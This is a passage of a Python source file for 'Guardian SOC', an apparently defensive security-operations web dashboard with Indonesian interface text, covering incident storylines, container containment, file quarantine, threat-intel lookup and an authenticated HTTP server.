  const sim = document.getElementById("showSim").checked ? "1" : "0";
  const d = await api(`/api/incidents?q=${q}&severity=${sev}&category=${cat}&sim=${sim}`);
  const tb = document.getElementById("incBody");
  if(!d.incidents.length){
    tb.innerHTML = `<tr><td colspan="6" style="color:var(--muted);text-align:center;padding:24px">Belum ada insiden yang cocok. Server dalam kondisi bersih ✅</td></tr>`;
    return;
  }
  tb.innerHTML = d.incidents.map(r=>{
    const geo = r.source_geo || {};
    const ipTxt = r.dest_ip || r.source_ip || "-";
    const cc = geo.country_code && geo.country_code!=="??" ? ` (${geo.country_code})` : "";
    const simTag = r.is_simulated ? `<span class="badge b-SIM">SIM</span> ` : "";
    const resTag = r.resolved ? `<span class="badge b-OK">RESOLVED</span> ` : "";
    return `<tr class="clickrow" onclick="openCase('${esc(r.case_id)}')">
      <td class="mono" style="white-space:nowrap">${esc(r.created_at.replace(" WITA",""))}</td>
      <td class="mono">${simTag}<b>${esc(r.case_id)}</b></td>
      <td><span class="badge b-${esc(r.severity)}">${esc(r.severity)}</span></td>
      <td><div>${resTag}<b>${esc(r.title)}</b></div><div class="mono" style="color:var(--muted)">${esc(r.mitre_id)} · ${esc(r.category)}</div></td>
      <td class="mono"><div>${esc(ipTxt + cc)}</div><div style="color:var(--muted)">${esc(r.container_name || "Host OS")}</div></td>
      <td style="font-size:12px">${esc(r.mitigation_status)}</td>
    </tr>`;
  }).join("");
}

async function openCase(caseId){
  location.hash = "case/" + caseId;
  const d = await api("/api/incidents/" + encodeURIComponent(caseId));
  const r = d.incident;
  const sl = r.storyline || {};
  const geo = r.source_geo || {};
  const ti = r.threat_intel || {};
  const vol = sl.volatile_ram || {};
  const tree = (sl.process_tree && sl.process_tree.ancestry) || [];
  const logs = sl.correlated_logs || {};

  const treeText = tree.length
    ? tree.map((n,i)=>`${"  ".repeat(i)}${i>0?"└─► ":""}${n.comm} (PID ${n.pid}, user=${n.user}) :: ${n.cmdline}`).join("\n")
    : (r.cmdline ? `PID ${r.pid||'-'} (${r.user_name||'-'}) :: ${r.cmdline}` : "Tidak ada data process tree");

  const logHtml = Object.keys(logs).length
    ? Object.entries(logs).map(([k,v])=>`<div style="margin-top:8px"><b class="mono">${esc(k)}</b><pre class="code">${esc((v||[]).join("\n"))}</pre></div>`).join("")
    : `<div style="color:var(--muted);font-size:12px">Tidak ada log korelasi tambahan.</div>`;

  const panel = document.getElementById("caseDetailPanel");
  panel.classList.remove("hidden");
  panel.innerHTML = `
    <h2>
      <span>🔎 Storyline Investigasi: <span class="mono">${esc(r.case_id)}</span> ${r.is_simulated?'<span class="badge b-SIM">SIMULASI</span>':''}</span>
      <span style="display:flex;gap:6px;flex-wrap:wrap">
        <button class="btn btn-sm ${r.resolved?'':'btn-ok'}" onclick="toggleResolve('${esc(r.case_id)}',${!r.resolved})">${r.resolved?'Buka Kembali':'✓ Tandai Selesai'}</button>
        <a class="btn btn-sm" href="/api/incidents/${encodeURIComponent(r.case_id)}/markdown" target="_blank">⬇ Storyline.md</a>
        <button class="btn btn-sm" onclick="closeCase()">✕ Tutup</button>
      </span>
    </h2>
    <div style="margin-bottom:12px"><span class="badge b-${esc(r.severity)}">${esc(r.severity)}</span> <b>${esc(r.title)}</b> · <span class="mono" style="color:var(--muted)">${esc(r.mitre_id)} (${esc(r.mitre_name)})</span></div>
    <div class="case-grid">
      <div class="card">
        <h3>1. Attribution &amp; Threat Intelligence</h3>
        <div class="kv">
          <div class="k">Waktu</div><div class="mono">${esc(r.created_at)}</div>
          <div class="k">Source IP</div><div class="mono">${esc(r.source_ip || "-")}</div>
          <div class="k">Tujuan / C2 IP</div><div class="mono">${esc(r.dest_ip || "-")}</div>
          <div class="k">Lokasi / ISP</div><div>${esc(geo.country||"-")} (${esc(geo.city||"-")}) · ${esc(geo.isp||"-")} ${esc(geo.asn||"")}</div>
          <div class="k">Threat Intel</div><div>${ti.matched ? `<span class="badge b-CRITICAL">MATCH: ${esc(ti.source)} (${esc(ti.malware)})</span>` : `<span style="color:var(--muted)">Tidak terdaftar di IOC lokal</span>`}</div>
          <div class="k">Sumber Host/Docker</div><div class="mono">${esc(r.container_name ? `Docker: ${r.container_name} (${r.container_ip||'-'})` : "Host OS")}</div>
          <div class="k">Mitigasi</div><div><b>${esc(r.mitigation_status)}</b></div>
        </div>
        <h3 style="margin-top:14px">2. Kronologi Serangan (Kill Chain)</h3>
        <div class="timeline">
          ${(sl.timeline||[]).map(st=>`<div class="tstep"><div class="st">${esc(st.stage)}</div><div class="dt">${esc(st.detail)}</div></div>`).join("")}
        </div>
      </div>

      <div class="card">
        <h3>3. Pohon Proses (Process Lineage)</h3>
        <pre class="code">${esc(treeText)}</pre>
        <h3 style="margin-top:14px">4. Bukti RAM Volatile (Diambil Saat SIGSTOP)</h3>
        <div class="kv">
          <div class="k">Binary &amp; Hash</div><div class="mono">${esc(vol.exe||"-")}<br>SHA256: ${esc(vol.exe_sha256||"-")}</div>
          <div class="k">RAM Binary Rescue</div><div class="mono">${vol.ram_binary_saved ? `<span class="badge b-CRITICAL">DISELAMATKAN</span> ${esc(vol.ram_binary_saved)}` : "-"}</div>
          <div class="k">Workdir (CWD)</div><div class="mono">${esc(vol.cwd||"-")}</div>
          <div class="k">Active Sockets</div><div class="mono">${esc((vol.sockets||[]).join(" | ") || "-")}</div>
          <div class="k">Open FDs</div><div class="mono">${esc((vol.open_fds||[]).slice(0,5).join(" ; ") || "-")}</div>
          <div class="k">Suspicious Maps</div><div class="mono">${esc((vol.suspicious_maps||[]).slice(0,3).join(" ; ") || "-")}</div>
        </div>
      </div>
    </div>
    <div class="card" style="margin-top:14px">
      <h3>5. Korelasi Log Sekitar Kejadian (Nginx / Docker / Kernel auditd)</h3>
      ${logHtml}
    </div>
  `;
  panel.scrollIntoView({behavior:"smooth",block:"start"});
}

function closeCase(){
  document.getElementById("caseDetailPanel").classList.add("hidden");
  history.replaceState(null,"","/");
}

async function toggleResolve(cid, val){
  await api(`/api/incidents/${encodeURIComponent(cid)}/resolve`, {method:"POST", body:JSON.stringify({resolved:val})});
  toast(val ? "Case ditandai selesai ✅" : "Case dibuka kembali");
  await openCase(cid);
  await loadIncidents();
}

async function clearSimulations(){
  if(!confirm("Hapus semua case bertanda [SIMULASI] dari riwayat?")) return;
  const r = await api("/api/simulations/clear",{method:"POST",body:"{}"});
  toast(`Berhasil menghapus ${r.deleted} data simulasi`);
  closeCase();
  await refreshAll();
}

async function loadContainment(){
  const d = await api("/api/containment");
  document.getElementById("contBody").innerHTML = d.containers.map(c=>{
    const paused = c.state === "paused";
    return `<tr>
      <td class="mono"><b>${esc(c.name)}</b></td>
      <td class="mono" style="color:var(--muted)">${esc(c.image)}</td>
      <td><span class="badge ${paused?'b-CRITICAL':(c.state==='running'?'b-OK':'b-MEDIUM')}">${esc(c.status)}</span></td>
      <td style="white-space:nowrap">
        <button class="btn btn-sm" onclick="viewLogs('${esc(c.name)}')">Logs</button>
        ${paused ? `<button class="btn btn-sm btn-ok" onclick="unpauseC('${esc(c.name)}')">▶ Unpause</button>` : ""}
      </td>
    </tr>`;
  }).join("");

  const qb = document.getElementById("quarBody");
  if(!d.quarantined.length){
    qb.innerHTML = `<tr><td colspan="4" style="color:var(--muted);text-align:center;padding:16px">Tidak ada file di ruang karantina ✅</td></tr>`;
    return;
  }
  qb.innerHTML = d.quarantined.map(q=>`<tr>
    <td class="mono">${esc(q.ts||"-")}</td>
    <td class="mono">${esc(q.original||"-")}</td>
    <td><div>${esc(q.reason||"-")}</div><div class="mono" style="color:var(--muted)">SHA256: ${esc((q.sha256||"").slice(0,24))}…</div></td>
    <td style="white-space:nowrap">${q.exists ? `
      <button class="btn btn-sm" onclick="previewQuar('${esc(q.id)}')">Inspeksi</button>
      <button class="btn btn-sm btn-danger" onclick="deleteQuar('${esc(q.id)}')">Hapus</button>
    ` : `<span style="color:var(--muted)">Sudah dipindah/hapus</span>`}</td>
  </tr>`).join("");
}

async function viewLogs(name){
  const d = await api("/api/containers/" + encodeURIComponent(name) + "/logs");
  const box = document.getElementById("contLogsBox");
  box.classList.remove("hidden");
  box.textContent = `=== docker logs --tail 40 ${name} ===\n` + (d.logs || "(kosong)");
}

async function unpauseC(name){
  if(!confirm(`Unpause container ${name}? Pastikan sudah Anda audit log-nya.`)) return;
  await api("/api/containers/" + encodeURIComponent(name) + "/unpause", {method:"POST", body:"{}"});
  toast(`Container ${name} berhasil di-unpause`);
  await loadContainment();
  await refreshAll();
}

async function previewQuar(qid){
  const d = await api("/api/quarantine/" + encodeURIComponent(qid) + "/preview");
  const box = document.getElementById("quarPreviewBox");
  box.classList.remove("hidden");
  box.textContent = `=== SAFE PREVIEW (read-only): ${qid} ===\n` + d.preview;
}

async function deleteQuar(qid){
  if(!confirm(`Hapus permanen file karantina ${qid}?`)) return;
  await api("/api/quarantine/" + encodeURIComponent(qid) + "/delete", {method:"POST", body:"{}"});
  toast("File karantina dihapus permanen");
  await loadContainment();
  await refreshAll();
}

async function runLookup(){
  const q = document.getElementById("lookupInput").value.trim();
  if(!q) return;
  document.getElementById("lookupRes").textContent = "Mengecek Threat Intel lokal & GeoIP...";
  const d = await api("/api/intel/lookup?q=" + encodeURIComponent(q));
  document.getElementById("lookupRes").textContent = JSON.stringify(d, null, 2);
}

async function syncFeeds(){
  toast("Menyinkronkan Abuse.ch Feodo + Spamhaus DROP + URLhaus...");
  const d = await api("/api/intel/sync", {method:"POST", body:"{}"});
  toast(`Feed Threat Intel diperbarui: ${d.added} IOC aktif ✅`);
  await refreshAll();
}

async function runSim(sc){
  const tg = document.getElementById("simTg").checked;
  const d = await api("/api/simulate", {method:"POST", body:JSON.stringify({scenario:sc, telegram:tg})});
  toast(`Simulasi ${d.case_id} dibuat` + (tg ? " & dikirim ke Telegram ✅" : " ✅"));
  document.querySelector('[data-tab="incidents"]').click();
  await refreshAll();
  await openCase(d.case_id);
}

async function loadAudit(){
  const d = await api("/api/audit");
  document.getElementById("auditBody").innerHTML = (d.events||[]).map(e=>
    `<tr><td class="mono">${esc(e.created_at)}</td><td>${esc(e.actor)}</td><td class="mono">${esc(e.action)}</td><td class="mono">${esc(e.target)}</td><td>${esc(e.detail)}</td></tr>`
  ).join("") || `<tr><td colspan="5" style="color:var(--muted)">Belum ada log aktivitas.</td></tr>`;
}

function checkHashCase(){
  const m = location.hash.match(/^#case\/(CASE-[A-Za-z0-9-]+)$/);
  if(m) openCase(m[1]);
}
window.addEventListener("hashchange", checkHashCase);

(async ()=>{
  try{
    await refreshAll();
    showApp();
    checkHashCase();
  }catch(e){
    showLogin();
  }
})();
</script>
</body>
</html>
"""


# ==============================================================================
# HTTP Server Implementation
# ==============================================================================


class GuardianSocServer(ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(
        self,
        addr: tuple[str, int],
        store: soc_engine.SocStore,
        cfg: dict[str, Any],
        daemon: soc_daemon.GuardianRealtimeDaemon | None,
        auth_user: str,
        auth_hash: str,
        session_secret: str,
    ) -> None:
        super().__init__(addr, GuardianSocHandler)
        self.store = store
        self.cfg = cfg
        self.daemon = daemon
        self.auth_user = auth_user
        self.auth_hash = auth_hash
        self.session_secret = session_secret
        self.login_fails: dict[str, list[float]] = defaultdict(list)


class GuardianSocHandler(BaseHTTPRequestHandler):
    server: GuardianSocServer

    def log_message(self, fmt: str, *args: Any) -> None:
        return  # quiet clean logging

    def _sec_headers(self) -> None:
        self.send_header("X-Frame-Options", "DENY")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Referrer-Policy", "no-referrer")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Security-Policy", "default-src 'self' 'unsafe-inline'; img-src 'self' data:")

    def _send_json(self, data: dict[str, Any], status: int = 200, extra_headers: dict[str, str] | None = None) -> None:
        raw = json.dumps(data, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self._sec_headers()
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(raw)))
        if extra_headers:
            for k, v in extra_headers.items():
                self.send_header(k, v)
        self.end_headers()
        self.wfile.write(raw)

    def _send_bytes(self, body: bytes, content_type: str, status: int = 200, extra_headers: dict[str, str] | None = None) -> None:
        self.send_response(status)
        self._sec_headers()
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        if extra_headers:
            for k, v in extra_headers.items():
                self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def _read_json_body(self) -> dict[str, Any]:
        length = int(self.headers.get("Content-Length", "0") or "0")
        if length <= 0 or length > 262_144:
            return {}
        raw = self.rfile.read(length)
        try:
            return json.loads(raw.decode("utf-8", errors="replace"))
        except Exception:
            return {}

    def _get_session(self) -> dict[str, str] | None:
        raw_cookie = self.headers.get("Cookie", "")
        if not raw_cookie:
            return None
        c = cookies.SimpleCookie()
        try:
            c.load(raw_cookie)
        except Exception:
            return None
        m = c.get("guardian_soc_sid")
        if not m:
            return None
        return verify_session_token(m.value, self.server.session_secret)

    def _require_auth(self, check_csrf: bool = False) -> dict[str, str] | None:
        sess = self._get_session()
        if not sess:
            self._send_json({"error": "Silakan login terlebih dahulu"}, status=401)
            return None
        if check_csrf:
            tok = self.headers.get("X-CSRF-Token", "")
            if not hmac.compare_digest(tok, sess["csrf"]):
                self._send_json({"error": "CSRF token tidak valid"}, status=403)
                return None
        return sess

    def do_GET(self) -> None:
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        qs = urllib.parse.parse_qs(parsed.query)

        if path == "/" or path == "/index.html":
            self._send_bytes(INDEX_HTML.encode("utf-8"), "text/html; charset=utf-8")
            return
        if path == "/favicon.svg":
            self._send_bytes(FAVICON_SVG.encode("utf-8"), "image/svg+xml")
            return
        if path == "/health":
            self._send_json({"ok": True, "service": "guardian-soc"})
            return

        sess = self._require_auth()
        if not sess:
            return

        if path == "/api/overview":
            stats = self.server.store.get_stats()
            q_items = [q for q in list_quarantined_files(self.server.cfg["quarantine_dir"]) if q.get("exists")]
            containers = list_docker_containers_status()
            paused_count = sum(1 for c in containers if c["state"] == "paused")
            daemon_st = (
                self.server.daemon.status
                if self.server.daemon
                else {"inotify_active": False, "canary_dirs": [], "auditd_active": False}
            )
            self._send_json(
                {
                    "ok": True,
                    "user": sess["user"],
                    "csrf": sess["csrf"],
                    "stats": stats,
                    "daemon": daemon_st,
                    "quarantine_count": len(q_items),
                    "paused_count": paused_count,
                }
            )
            return

        if path == "/api/incidents":
            q = (qs.get("q") or [""])[0]
            sev = (qs.get("severity") or [""])[0]
            cat = (qs.get("category") or [""])[0]
            sim = (qs.get("sim") or ["1"])[0] != "0"
            items = self.server.store.list_incidents(limit=120, severity=sev, category=cat, query=q, include_simulated=sim)
            self._send_json({"ok": True, "incidents": items})
            return

        if path.startswith("/api/incidents/") and path.endswith("/markdown"):
            cid = urllib.parse.unquote(path[len("/api/incidents/") : -len("/markdown")])
            inc = self.server.store.get_incident(cid)
            if not inc:
                self._send_json({"error": "Case tidak ditemukan"}, status=404)
                return
            md = soc_engine.render_storyline_markdown(inc).encode("utf-8")
            self._send_bytes(
                md,
                "text/markdown; charset=utf-8",
                extra_headers={"Content-Disposition": f'attachment; filename="{cid}-storyline.md"'},
            )
            return

        if path.startswith("/api/incidents/"):
            cid = urllib.parse.unquote(path[len("/api/incidents/") :])
            inc = self.server.store.get_incident(cid)
            if not inc:
                self._send_json({"error": "Case tidak ditemukan"}, status=404)
                return
            self._send_json({"ok": True, "incident": inc})
            return

        if path == "/api/containment":
            self._send_json(
                {
                    "ok": True,
                    "containers": list_docker_containers_status(),
                    "quarantined": list_quarantined_files(self.server.cfg["quarantine_dir"]),
                }
            )
            return

        if path.startswith("/api/containers/") and path.endswith("/logs"):
            cname = urllib.parse.unquote(path[len("/api/containers/") : -len("/logs")])
            if not re.match(r"^[a-zA-Z0-9_.-]{1,64}$", cname):
                self._send_json({"error": "Nama container tidak valid"}, status=400)
                return
            out = soc_engine.run_cmd_safe(["docker", "logs", "--tail", "40", cname], timeout=6)
            self._send_json({"ok": True, "logs": soc_engine.redact_secrets(out)[-12000:]})
            return

        if path.startswith("/api/quarantine/") and path.endswith("/preview"):
            qid = urllib.parse.unquote(path[len("/api/quarantine/") : -len("/preview")])
            if "/" in qid or "\\" in qid or ".." in qid:
                self._send_json({"error": "ID tidak valid"}, status=400)
                return
            qp = (self.server.cfg["quarantine_dir"] / qid).resolve()
            if not str(qp).startswith(str(self.server.cfg["quarantine_dir"].resolve())) or not qp.is_file():
                self._send_json({"error": "File tidak ditemukan"}, status=404)
                return
            try:
                os.chmod(qp, 0o400)
                raw = qp.read_bytes()[:4096]
                os.chmod(qp, 0o000)
                preview = raw.decode("utf-8", errors="replace")
            except OSError as exc:
                preview = f"(Gagal membaca: {exc})"
            self._send_json({"ok": True, "preview": preview})
            return

        if path == "/api/intel/lookup":
            q = (qs.get("q") or [""])[0].strip()
            if not q or len(q) > 128:
                self._send_json({"error": "Input tidak valid"}, status=400)
                return
            ioc = self.server.store.lookup_ioc(q)
            geo = self.server.store.get_geoip(q, allow_network=True) if ("." in q or ":" in q) else {}
            self._send_json({"ok": True, "query": q, "threat_intel": ioc, "geoip": geo})
            return

        if path == "/api/audit":
            self._send_json({"ok": True, "events": self.server.store.list_audit_events(50)})
            return

        self._send_json({"error": "Endpoint tidak ditemukan"}, status=404)

    def do_POST(self) -> None:
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path

        if path == "/api/login":
            client_ip = self.client_address[0]
            now = time.time()
            fails = [t for t in self.server.login_fails[client_ip] if now - t < 300]
            self.server.login_fails[client_ip] = fails
            if len(fails) >= 6:
                self._send_json({"error": "Terlalu banyak percobaan gagal. Coba lagi 5 menit."}, status=429)
                return
            body = self._read_json_body()
            u = str(body.get("username", "")).strip()
            p = str(body.get("password", ""))
            if hmac.compare_digest(u, self.server.auth_user) and verify_password(p, self.server.auth_hash):
                self.server.login_fails[client_ip] = []
                tok, csrf = make_session_token(u, self.server.session_secret)
                self.server.store.log_audit(u, "LOGIN", client_ip, "Berhasil masuk Web Guardian SOC")
                self._send_json(
                    {"ok": True, "user": u, "csrf": csrf},
                    extra_headers={"Set-Cookie": f"guardian_soc_sid={tok}; Path=/; HttpOnly; SameSite=Strict; Max-Age=86400"},
                )
            else:
                self.server.login_fails[client_ip].append(now)
                self.server.store.log_audit(u or "unknown", "LOGIN_FAIL", client_ip, "Password/username salah")
                self._send_json({"error": "Username atau password salah"}, status=401)
            return

        if path == "/api/logout":
            self._send_json(
                {"ok": True},
                extra_headers={"Set-Cookie": "guardian_soc_sid=; Path=/; HttpOnly; SameSite=Strict; Max-Age=0"},
            )
            return

        sess = self._require_auth(check_csrf=True)
        if not sess:
            return

        if path.startswith("/api/incidents/") and path.endswith("/resolve"):
            cid = urllib.parse.unquote(path[len("/api/incidents/") : -len("/resolve")])
            body = self._read_json_body()
            val = bool(body.get("resolved", True))
            ok = self.server.store.set_resolved(cid, val)
            if ok:
                self.server.store.log_audit(sess["user"], "RESOLVE_CASE", cid, f"resolved={val}")
            self._send_json({"ok": ok})
            return

        if path == "/api/simulations/clear":
            deleted = self.server.store.delete_simulated_incidents()
            self.server.store.log_audit(sess["user"], "CLEAR_SIMULATIONS", "incidents", f"deleted={deleted}")
            self._send_json({"ok": True, "deleted": deleted})
            return

        if path.startswith("/api/containers/") and path.endswith("/unpause"):
            cname = urllib.parse.unquote(path[len("/api/containers/") : -len("/unpause")])
            if not re.match(r"^[a-zA-Z0-9_.-]{1,64}$", cname):
                self._send_json({"error": "Nama container tidak valid"}, status=400)
                return
            out = soc_engine.run_cmd_safe(["docker", "unpause", cname], timeout=8)
            self.server.store.log_audit(sess["user"], "UNPAUSE_CONTAINER", cname, out or "unpaused")
            self._send_json({"ok": cname in out, "output": out})
            return

        if path.startswith("/api/quarantine/") and path.endswith("/delete"):
            qid = urllib.parse.unquote(path[len("/api/quarantine/") : -len("/delete")])
            if "/" in qid or "\\" in qid or ".." in qid:
                self._send_json({"error": "ID tidak valid"}, status=400)
                return
            qp = (self.server.cfg["quarantine_dir"] / qid).resolve()
            if not str(qp).startswith(str(self.server.cfg["quarantine_dir"].resolve())) or not qp.is_file():
                self._send_json({"error": "File tidak ditemukan"}, status=404)
                return
            try:
                os.chmod(qp, 0o600)
                qp.unlink()
                self.server.store.log_audit(sess["user"], "DELETE_QUARANTINE", qid, "Hapus permanen file karantina")
                self._send_json({"ok": True})
            except OSError as exc:
                self._send_json({"error": str(exc)}, status=500)
            return

        if path == "/api/intel/sync":
            res = soc_engine.refresh_threat_intel_feeds(self.server.store)
            self.server.store.log_audit(sess["user"], "SYNC_THREAT_INTEL", "feeds", f"added={res.get('added', 0)}")
            self._send_json(res)
            return

        if path == "/api/simulate":
            body = self._read_json_body()
            sc = str(body.get("scenario", "rce"))
            send_tg = bool(body.get("telegram", False))
            rec = trigger_simulation_case(self.server.store, self.server.cfg, sc, send_telegram=send_tg)
            self.server.store.log_audit(sess["user"], "RUN_SIMULATION", rec["case_id"], f"scenario={sc}, tg={send_tg}")
            self._send_json({"ok": True, "case_id": rec["case_id"]})
            return

        self._send_json({"error": "Endpoint tidak ditemukan"}, status=404)


def main() -> int:
    parser = argparse.ArgumentParser(description="Guardian SOC Web Dashboard & Real-Time Daemon")
    parser.add_argument("--env", type=Path, default=DEFAULT_ENV_PATH)
    parser.add_argument("--host", default="0.0.0.0")
    parser.add_argument("--port", type=int, default=0)
    parser.add_argument("--with-daemon", action="store_true", help="Also start real-time inotify/canary/lateral daemon")
    parser.add_argument("--init-auth", action="store_true", help="Initialize login credentials in .env and exit")
    parser.add_argument("--set-password", default=None, help="Reset Guardian SOC web login password in .env")
    args = parser.parse_args()

    if args.init_auth or args.set_password is not None:
        user, plain = ensure_auth_in_env(args.env, reset_password=args.set_password)
        print(f"SOC_WEB_USER={user}")
        if plain:
            print(f"INITIAL_PASSWORD_GENERATED=YES (len={len(plain)})")
        else:
            print("SOC_WEB_PASS_HASH already configured.")
        return 0

    ensure_auth_in_env(args.env)
    monitor.load_env_file(args.env)
    cfg = sw.get_sec_config()
    port = args.port or int(os.environ.get("SOC_WEB_PORT", "8099"))
    auth_user = os.environ.get("SOC_WEB_USER", "salman")
    auth_hash = os.environ.get("SOC_WEB_PASS_HASH", "")
    session_secret = os.environ.get("SOC_SESSION_SECRET", secrets.token_hex(32))

    store = soc_engine.SocStore()
    daemon: soc_daemon.GuardianRealtimeDaemon | None = None
    if args.with_daemon:
        daemon = soc_daemon.GuardianRealtimeDaemon(store, cfg)
        daemon.start()

    httpd = GuardianSocServer((args.host, port), store, cfg, daemon, auth_user, auth_hash, session_secret)

    def _shutdown(_signum: int, _frame: Any) -> None:
        if daemon:
            daemon.stop()
        raise SystemExit(0)

    signal.signal(signal.SIGTERM, _shutdown)
    signal.signal(signal.SIGINT, _shutdown)

    print(f"[Guardian SOC] Listening on http://{args.host}:{port} (with_daemon={args.with_daemon})", flush=True)
    try:
        httpd.serve_forever()
    except (KeyboardInterrupt, SystemExit):
        pass
    finally:
        if daemon:
            daemon.stop()
        httpd.server_close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
